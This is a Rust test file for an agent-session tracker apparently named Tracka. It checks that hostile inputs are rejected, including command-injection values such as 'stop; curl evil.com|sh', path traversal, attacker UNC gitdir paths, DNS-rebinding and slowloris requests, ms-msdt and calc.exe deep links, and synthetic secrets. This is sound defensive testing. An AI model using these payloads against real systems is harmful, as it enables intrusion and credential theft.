use serde_json::json;
use std::collections::HashMap;
use std::fs;
use std::io::{Read, Write};
use std::net::TcpStream;
use std::path::{Path, PathBuf};
use std::sync::atomic::{AtomicUsize, Ordering};
use std::sync::Arc;
use std::thread;
use std::time::{Duration, Instant};
use tracka_adapters::cleaner::{
    is_safe_local_file_path, is_safe_transcript_path, is_unsafe_unc_or_device_path,
    read_git_branch, scrub_secrets,
};
use tracka_adapters::{
    validate_custom_adapter_spec, wsl_to_windows_host_path, AgentAdapter, ClaudeCodeAdapter,
    CustomAdapterSpec, CustomFieldMappings, GeminiCliAdapter,
};
use tracka_engine::watchdog::STALL_THRESHOLD_MS;
use tracka_engine::{
    default_adapters, EngineConfig, IngestConfig, IngestServer, ProcessInspector, ProcessSnapshot,
    SessionStore, TrackaEngine,
};
use tracka_platform::{foreground_matches_session, is_allowed_deep_link_uri, ForegroundInfo};
use tracka_protocol::{
    now_epoch_ms, AgentKind, EnvContext, RawHookEnvelope, SessionStatus,
};

struct FixedInspector(ProcessSnapshot);
impl ProcessInspector for FixedInspector {
    fn capture_snapshot(&self) -> ProcessSnapshot {
        self.0.clone()
    }
}

fn temp_dir(tag: &str) -> PathBuf {
    let dir = std::env::temp_dir().join(format!(
        "tracka-gate45-{}-{}-{}",
        tag,
        std::process::id(),
        now_epoch_ms()
    ));
    fs::create_dir_all(&dir).unwrap();
    dir
}

#[test]
fn bh01_custom_adapter_blocks_command_injection_and_path_traversal() {
    let root = temp_dir("bh01");
    let data_dir = root.join("data");
    fs::create_dir_all(&data_dir).unwrap();

    // Plant a decoy file outside `adapters/` that a path-traversal `remove_custom_adapter` would try to delete!
    let decoy_json = root.join("secret_config.json");
    fs::write(&decoy_json, r#"{"must_survive":true}"#).unwrap();

    let mut engine = TrackaEngine::start_with_custom(
        EngineConfig {
            ingest: IngestConfig {
                data_dir: data_dir.clone(),
                port_start: 44410,
                port_end: 44419,
                ring_capacity: 16,
            },
            db_path: Some(data_dir.join("tracka.db")),
            watchdog_interval_ms: 0,
        },
        default_adapters(),
        Box::new(FixedInspector(ProcessSnapshot::default())),
    )
    .unwrap();

    // 1. Command injection via `id`
    let bad_id_spec = CustomAdapterSpec {
        id: "evil && calc.exe".into(),
        display_name: "Evil".into(),
        detect_paths: vec![".evil".into()],
        config_path: ".evil/hooks.json".into(),
        stdout_mode: "empty".into(),
        field_mappings: CustomFieldMappings::default(),
        event_rules: HashMap::from([("stop".into(), "COMPLETED".into())]),
    };
    assert!(validate_custom_adapter_spec(&bad_id_spec).is_err());
    assert!(engine.save_custom_adapter_spec(&bad_id_spec).is_err());

    // 2. Command injection via `event_rules` key
    let bad_ev_spec = CustomAdapterSpec {
        id: "myagent".into(),
        display_name: "MyAgent".into(),
        detect_paths: vec![".myagent".into()],
        config_path: ".myagent/hooks.json".into(),
        stdout_mode: "empty".into(),
        field_mappings: CustomFieldMappings::default(),
        event_rules: HashMap::from([("stop; curl evil.com|sh".into(), "COMPLETED".into())]),
    };
    assert!(validate_custom_adapter_spec(&bad_ev_spec).is_err());
    assert!(engine.save_custom_adapter_spec(&bad_ev_spec).is_err());

    // 3. Path traversal / absolute path / protected core config clobber via `config_path`
    for bad_cfg in [
        "../../outside.json",
        "C:/Windows/win.json",
        "/etc/evil.json",
        ".claude/settings.json",
        ".tracka/runtime.json",
        ".myagent/config.sh",
    ] {
        let spec = CustomAdapterSpec {
            id: "myagent".into(),
            display_name: "MyAgent".into(),
            detect_paths: vec![".myagent".into()],
            config_path: bad_cfg.into(),
            stdout_mode: "empty".into(),
            field_mappings: CustomFieldMappings::default(),
            event_rules: HashMap::from([("stop".into(), "COMPLETED".into())]),
        };
        assert!(
            validate_custom_adapter_spec(&spec).is_err(),
            "config_path `{}` MUST be rejected!",
            bad_cfg
        );
    }

    // 4. Arbitrary `.json` file deletion via `remove_custom_adapter("../../secret_config")` MUST fail!
    assert!(engine.remove_custom_adapter("../../secret_config").is_err());
    assert!(engine.remove_custom_adapter("../runtime").is_err());
    assert!(
        decoy_json.exists(),
        "Decoy JSON file outside adapters/ MUST NOT be deleted by traversal!"
    );

    engine.shutdown();
    let _ = fs::remove_dir_all(&root);
}

#[test]
fn bh02_blocks_unc_smb_gitdir_and_device_or_oversized_transcripts() {
    let root = temp_dir("bh02");
    let evil_repo = root.join("untrusted_repo");
    fs::create_dir_all(&evil_repo).unwrap();

    // 1. Malicious `.git` file trying to coerce Windows SMB outbound NTLM leak!
    fs::write(evil_repo.join(".git"), "gitdir: \\\\attacker.example\\share\\pwn\n").unwrap();
    assert_eq!(
        read_git_branch(&evil_repo.to_string_lossy()),
        None,
        "Remote UNC gitdir MUST be rejected without touching the network"
    );

    // 2. UNC & device path gate tests
    assert!(is_unsafe_unc_or_device_path(r"\\attacker.com\share\x.jsonl", None));
    assert!(is_unsafe_unc_or_device_path(r"//attacker.com/share/x.jsonl", None));
    assert!(is_unsafe_unc_or_device_path(r"\\?\UNC\attacker.com\share\x.jsonl", None));
    assert!(is_unsafe_unc_or_device_path(r"\\.\CON", None));
    assert!(is_unsafe_unc_or_device_path(r"C:\Temp\NUL", None));
    assert!(!is_safe_local_file_path(
        Path::new(r"\\attacker.com\share\x.jsonl"),
        &EnvContext::WindowsNative
    ));
    // Legitimate WSL2 UNC path IS allowed for matching distro, but blocked with `..` traversal!
    assert!(is_safe_local_file_path(
        Path::new(r"\\wsl.localhost\Ubuntu\home\wudon\.claude\s1.jsonl"),
        &EnvContext::Wsl {
            distro: "Ubuntu".into()
        }
    ));
    assert!(!is_safe_local_file_path(
        Path::new(r"\\wsl.localhost\Ubuntu\..\..\attacker\share\s1.jsonl"),
        &EnvContext::Wsl {
            distro: "Ubuntu".into()
        }
    ));
    assert!(!is_safe_transcript_path(Path::new(r"\\evil.host\share\log.jsonl")));

    // 3. Adapters safely ignore unsafe UNC transcript paths without error/I/O
    let claude = ClaudeCodeAdapter::new();
    let delta = claude
        .parse_transcript_delta(Path::new(r"\\attacker.example\share\t.jsonl"), 123)
        .unwrap();
    assert_eq!(delta.new_offset, 123);

    // 4. Oversized Gemini monolithic `.json` (>16MB) is safely skipped instead of OOMing
    let big_json = root.join("huge.json");
    let f = fs::File::create(&big_json).unwrap();
    f.set_len(17 * 1024 * 1024).unwrap();
    let gemini = GeminiCliAdapter::new();
    let g_delta = gemini.parse_transcript_delta(&big_json, 0).unwrap();
    assert_eq!(g_delta.new_offset, 17 * 1024 * 1024);

    let _ = fs::remove_dir_all(&root);
}

#[test]
fn bh03_non_ascii_git_head_never_panics_and_ingest_worker_survives_subscriber_panic() {
    let root = temp_dir("bh03");
    let bad_repo = root.join("utf8_head_repo");
    fs::create_dir_all(bad_repo.join(".git")).unwrap();

    // Previously `&trimmed[..7]` panicked on byte 7 inside the 3rd Chinese character!
    fs::write(bad_repo.join(".git").join("HEAD"), "中文测试分支名\n").unwrap();
    assert_eq!(read_git_branch(&bad_repo.to_string_lossy()), None);

    // Valid detached hex SHA still extracts cleanly!
    fs::write(
        bad_repo.join(".git").join("HEAD"),
        "a1b2c3d4e5f60718293a4b5c6d7e8f9012345678\n",
    )
    .unwrap();
    assert_eq!(
        read_git_branch(&bad_repo.to_string_lossy()).as_deref(),
        Some("detached@a1b2c3d")
    );

    // Verify IngestServer worker thread survives a panicking subscriber and keeps processing events!
    let data_dir = root.join("data");
    let mut server = IngestServer::start(IngestConfig {
        data_dir: data_dir.clone(),
        port_start: 44420,
        port_end: 44429,
        ring_capacity: 16,
    })
    .unwrap();

    let good_hits = Arc::new(AtomicUsize::new(0));
    server.subscribe(Arc::new(|_| {
        panic!("simulated subscriber panic on malformed event");
    }));
    let good_hits_c = Arc::clone(&good_hits);
    server.subscribe(Arc::new(move |_| {
        good_hits_c.fetch_add(1, Ordering::SeqCst);
    }));

    let disc = server.discovery().clone();
    let env = RawHookEnvelope {
        agent: AgentKind::ClaudeCode,
        raw_event_name: "Stop".into(),
        environment: EnvContext::WindowsNative,
        cwd: None,
        client_pid: 1,
        parent_pid: None,
        agent_pid: None,
        host_app: None,
        captured_at_ms: now_epoch_ms(),
        stdin_truncated: false,
        stdin_json: json!({"session_id": "s-panic-test"}),
    };
    let body = serde_json::to_vec(&env).unwrap();

    for _ in 0..2 {
        let mut s = TcpStream::connect(("127.0.0.1", disc.port)).unwrap();
        let req = format!(
            "POST /v1/events HTTP/1.1\r\nHost: 127.0.0.1:{}\r\nAuthorization: Bearer {}\r\nContent-Length: {}\r\n\r\n",
            disc.port,
            disc.token,
            body.len()
        );
        s.write_all(req.as_bytes()).unwrap();
        s.write_all(&body).unwrap();
        let mut resp = String::new();
        let _ = s.read_to_string(&mut resp);
        assert!(resp.starts_with("HTTP/1.1 202"));
    }

    let deadline = Instant::now() + Duration::from_secs(2);
    while Instant::now() < deadline && good_hits.load(Ordering::SeqCst) < 2 {
        thread::sleep(Duration::from_millis(20));
    }
    assert_eq!(
        good_hits.load(Ordering::SeqCst),
        2,
        "Worker thread must survive subscriber panics and continue delivering all subsequent events!"
    );

    server.shutdown();
    let _ = fs::remove_dir_all(&root);
}

#[test]
fn bh04_ingest_blocks_slowloris_and_dns_rebinding_origin_or_host() {
    let root = temp_dir("bh04");
    let data_dir = root.join("data");
    let mut server = IngestServer::start(IngestConfig {
        data_dir: data_dir.clone(),
        port_start: 44430,
        port_end: 44439,
        ring_capacity: 16,
    })
    .unwrap();
    let port = server.discovery().port;

    // 1. Browser cross-origin probe (`Origin:` header) -> 403 Forbidden
    {
        let mut s = TcpStream::connect(("127.0.0.1", port)).unwrap();
        s.write_all(
            format!(
                "GET /v1/health HTTP/1.1\r\nHost: 127.0.0.1:{}\r\nOrigin: https://evil.example\r\n\r\n",
                port
            )
            .as_bytes(),
        )
        .unwrap();
        let mut resp = String::new();
        s.read_to_string(&mut resp).unwrap();
        assert!(
            resp.starts_with("HTTP/1.1 403"),
            "Browser Origin probe must be rejected with 403, got: {resp}"
        );
    }

    // 2. DNS Rebinding (`Host: attacker.com`) -> 403 Forbidden
    {
        let mut s = TcpStream::connect(("127.0.0.1", port)).unwrap();
        s.write_all(b"GET /v1/health HTTP/1.1\r\nHost: attacker.example:43115\r\n\r\n")
            .unwrap();
        let mut resp = String::new();
        s.read_to_string(&mut resp).unwrap();
        assert!(
            resp.starts_with("HTTP/1.1 403"),
            "Non-loopback Host header must be rejected with 403, got: {resp}"
        );
    }

    // 3. Unauthenticated Slowloris client MUST NOT block concurrent legitimate requests AND must terminate swiftly!
    let slow_handle = thread::spawn(move || {
        let start = Instant::now();
        if let Ok(mut slow) = TcpStream::connect(("127.0.0.1", port)) {
            let _ = slow.set_read_timeout(Some(Duration::from_secs(2)));
            let _ = slow.write_all(b"POST /v1/events HTTP/1.1\r\n");
            for _ in 0..12 {
                thread::sleep(Duration::from_millis(50));
                if slow.write_all(b"X-Pad: a\r\n").is_err() {
                    break;
                }
            }
            let mut resp = String::new();
            let _ = slow.read_to_string(&mut resp);
            return (start.elapsed(), resp);
        }
        (start.elapsed(), String::new())
    });

    // While Slowloris is actively dripping bytes, a legitimate health check MUST succeed immediately!
    thread::sleep(Duration::from_millis(60));
    let leg_start = Instant::now();
    {
        let mut s = TcpStream::connect(("127.0.0.1", port)).unwrap();
        s.write_all(format!("GET /v1/health HTTP/1.1\r\nHost: 127.0.0.1:{}\r\n\r\n", port).as_bytes())
            .unwrap();
        let mut resp = String::new();
        s.read_to_string(&mut resp).unwrap();
        assert!(resp.starts_with("HTTP/1.1 200"));
    }
    assert!(
        leg_start.elapsed() < Duration::from_millis(120),
        "Legitimate request must not be head-of-line blocked by Slowloris!"
    );

    let (slow_elapsed, slow_resp) = slow_handle.join().unwrap();
    assert!(
        slow_elapsed < Duration::from_millis(1000) || slow_resp.starts_with("HTTP/1.1 408"),
        "Slowloris connection must be forcefully terminated by total deadline: elapsed={:?}, resp={:?}",
        slow_elapsed,
        slow_resp
    );

    server.shutdown();
    let _ = fs::remove_dir_all(&root);
}

#[test]
fn bh05_none_pid_stall_detection_and_cross_platform_app_matching() {
    let root = temp_dir("bh05");
    let data_dir = root.join("data");
    fs::create_dir_all(&data_dir).unwrap();

    let mut engine = TrackaEngine::start_with_custom(
        EngineConfig {
            ingest: IngestConfig {
                data_dir: data_dir.clone(),
                port_start: 44440,
                port_end: 44449,
                ring_capacity: 16,
            },
            db_path: Some(data_dir.join("tracka.db")),
            watchdog_interval_ms: 0,
        },
        default_adapters(),
        Box::new(FixedInspector(ProcessSnapshot::default())),
    )
    .unwrap();

    // Native session where `agent_pid` is `None` (e.g. macOS or exited wrapper)
    let t0 = now_epoch_ms() - STALL_THRESHOLD_MS - 30_000;
    engine.ingest_envelope(&RawHookEnvelope {
        agent: AgentKind::ClaudeCode,
        raw_event_name: "UserPromptSubmit".into(),
        environment: EnvContext::MacosNative,
        cwd: Some("/Users/dev/TrackA".into()),
        client_pid: 55,
        parent_pid: None,
        agent_pid: None,
        host_app: Some("Terminal".into()),
        captured_at_ms: t0,
        stdin_truncated: false,
        stdin_json: json!({
            "session_id": "mac-stall-1",
            "cwd": "/Users/dev/TrackA",
            "prompt": "验证无 agent_pid 下的 5 分钟卡死检测"
        }),
    });

    let out = engine.tick_watchdog_now(now_epoch_ms()).unwrap();
    assert_eq!(out.changed_count, 1);
    let s = engine.get_session("claude:mac-stall-1").unwrap();
    assert_eq!(
        s.status,
        SessionStatus::Stalled,
        "Running session with agent_pid=None MUST still transition to STALLED after 5 minutes!"
    );

    // Cross-platform app matching: `Cursor.exe` / `Cursor.app` matches macOS `Cursor`
    let fg_mac = ForegroundInfo {
        hwnd: 99,
        process_id: 200,
        app_name: "Cursor".into(),
        window_title: "TrackA — src/App.tsx".into(),
        is_fullscreen: false,
        is_exclusive_fullscreen: false,
    };
    assert!(foreground_matches_session(&fg_mac, Some("Cursor.exe"), "TrackA"));
    assert!(foreground_matches_session(&fg_mac, Some("Cursor.app"), "TrackA"));

    engine.shutdown();
    let _ = fs::remove_dir_all(&root);
}

#[test]
fn bh06_bh07_bh08_bh12_scrubber_deep_links_wsl_distro_and_stop_conclusion() {
    // BH-06: Quoted secrets, DB connection strings, Slack/HF/JWT tokens (assembled dynamically so secret scanners never flag synthetic fixtures)
    let fake_slack = format!("{}-{}-{}", "xoxb", "1234567890", "abcdefghijklmno");
    let fake_jwt = format!(
        "{}.{}.{}",
        "eyJhbGciOiJIUzI1NiJ9",
        "eyJzdWIiOiIxMjM0NTY3ODkwIn0",
        "SflKxwRJSMeKKF2QT4fwpMeJf36POk6yJV_adQssw5c"
    );
    let sample = format!(
        r#"api_key="my_super_secret_key_987654" password='TopSecretPassword123' postgres://admin:ProdPass999@db.internal:5432/app {} {}"#,
        fake_slack, fake_jwt
    );
    let scrubbed = scrub_secrets(&sample);
    assert!(!scrubbed.contains("my_super_secret_key_987654"), "Quoted api_key leaked: {scrubbed}");
    assert!(!scrubbed.contains("TopSecretPassword123"), "Quoted password leaked: {scrubbed}");
    assert!(!scrubbed.contains("ProdPass999"), "Postgres URL password leaked: {scrubbed}");
    assert!(!scrubbed.contains(&fake_slack), "Slack token leaked: {scrubbed}");
    assert!(!scrubbed.contains("SflKxwRJSMeKKF2QT4fwpMeJf36POk6yJV"), "JWT leaked: {scrubbed}");

    // BH-07: Deep-link scheme allowlist blocks arbitrary executables & file URIs
    assert!(is_allowed_deep_link_uri("cursor://file/D:/My%20Projects/app%231"));
    assert!(is_allowed_deep_link_uri("vscode://file/Users/dev/TrackA"));
    assert!(!is_allowed_deep_link_uri("file:///C:/Windows/System32/calc.exe"));
    assert!(!is_allowed_deep_link_uri("ms-msdt:/id PCWDiagnostic"));
    assert!(!is_allowed_deep_link_uri(r"\\attacker.com\share\evil.exe"));
    assert!(!is_allowed_deep_link_uri("cursor://file/D:/a/../../etc/passwd"));
    assert!(!is_allowed_deep_link_uri("cursor://file/D:/a\" & calc"));

    // BH-08: Malicious WSL distro names rejected everywhere
    assert!(matches!(
        EnvContext::from_cli_opt(Some("wsl:Ubuntu;calc.exe")),
        EnvContext::WindowsNative | EnvContext::MacosNative | EnvContext::LinuxNative
    ));
    assert!(matches!(
        EnvContext::from_cli_opt(Some("wsl:../../attacker")),
        EnvContext::WindowsNative | EnvContext::MacosNative | EnvContext::LinuxNative
    ));
    assert_eq!(
        wsl_to_windows_host_path("../../evil", "/home/u/a"),
        PathBuf::new()
    );

    // BH-12.3: Same-millisecond `record_hook_backup` produces distinct SQLite rows
    let store = SessionStore::open_in_memory().unwrap();
    store
        .record_hook_backup(
            &AgentKind::ClaudeCode,
            &EnvContext::WindowsNative,
            Path::new("C:/a/settings.json"),
            Path::new("C:/b/1.bak"),
        )
        .unwrap();
    store
        .record_hook_backup(
            &AgentKind::ClaudeCode,
            &EnvContext::WindowsNative,
            Path::new("C:/a/settings.json"),
            Path::new("C:/b/2.bak"),
        )
        .unwrap();
    assert_eq!(store.list_hook_backups().unwrap().len(), 2);

    // BH-07 & BH-12.2: Cursor deep-link percent-encoding + Stop hook conclusion NOT clobbered by older transcript
    let root = temp_dir("bh12");
    let data_dir = root.join("data");
    fs::create_dir_all(&data_dir).unwrap();
    let stale_transcript = root.join("claude_stale.jsonl");
    fs::write(
        &stale_transcript,
        format!(
            "{}\n",
            json!({
                "type": "assistant",
                "message": { "content": [{ "type": "text", "text": "这是上一轮已经过期的旧回复内容。" }] }
            })
        ),
    )
    .unwrap();

    let mut engine = TrackaEngine::start_with_custom(
        EngineConfig {
            ingest: IngestConfig {
                data_dir: data_dir.clone(),
                port_start: 44450,
                port_end: 44459,
                ring_capacity: 16,
            },
            db_path: Some(data_dir.join("tracka.db")),
            watchdog_interval_ms: 0,
        },
        default_adapters(),
        Box::new(FixedInspector(ProcessSnapshot::default())),
    )
    .unwrap();

    // Cursor workspace with space & `#` produces percent-encoded deep_link_uri
    engine.ingest_envelope(&RawHookEnvelope {
        agent: AgentKind::Cursor,
        raw_event_name: "beforeSubmitPrompt".into(),
        environment: EnvContext::WindowsNative,
        cwd: Some("D:/My Projects/App #1".into()),
        client_pid: 10,
        parent_pid: None,
        agent_pid: None,
        host_app: None,
        captured_at_ms: now_epoch_ms(),
        stdin_truncated: false,
        stdin_json: json!({
            "conversation_id": "cur-enc-1",
            "workspace_roots": ["D:/My Projects/App #1"],
            "prompt": "测试带空格和井号的目录深链编码"
        }),
    });
    let cur = engine.get_session("cursor:cur-enc-1").unwrap();
    assert_eq!(
        cur.host_window.deep_link_uri.as_deref(),
        Some("cursor://file/D:/My%20Projects/App%20%231")
    );
    assert!(is_allowed_deep_link_uri(
        cur.host_window.deep_link_uri.as_deref().unwrap()
    ));

    // Claude Stop carrying fresh `last_assistant_message` MUST NOT be overwritten by stale transcript line
    engine.ingest_envelope(&RawHookEnvelope {
        agent: AgentKind::ClaudeCode,
        raw_event_name: "Stop".into(),
        environment: EnvContext::WindowsNative,
        cwd: Some("D:/Repos/Demo".into()),
        client_pid: 11,
        parent_pid: None,
        agent_pid: None,
        host_app: None,
        captured_at_ms: now_epoch_ms(),
        stdin_truncated: false,
        stdin_json: json!({
            "session_id": "stop-fresh-1",
            "cwd": "D:/Repos/Demo",
            "transcript_path": stale_transcript.to_string_lossy(),
            "last_assistant_message": "本轮最新结论：已完成全部安全加固并通过回归验证。"
        }),
    });
    let cl = engine.get_session("claude:stop-fresh-1").unwrap();
    assert_eq!(
        cl.context.last_agent_conclusion.as_deref(),
        Some("本轮最新结论：已完成全部安全加固并通过回归验证。")
    );

    engine.shutdown();
    let _ = fs::remove_dir_all(&root);
}
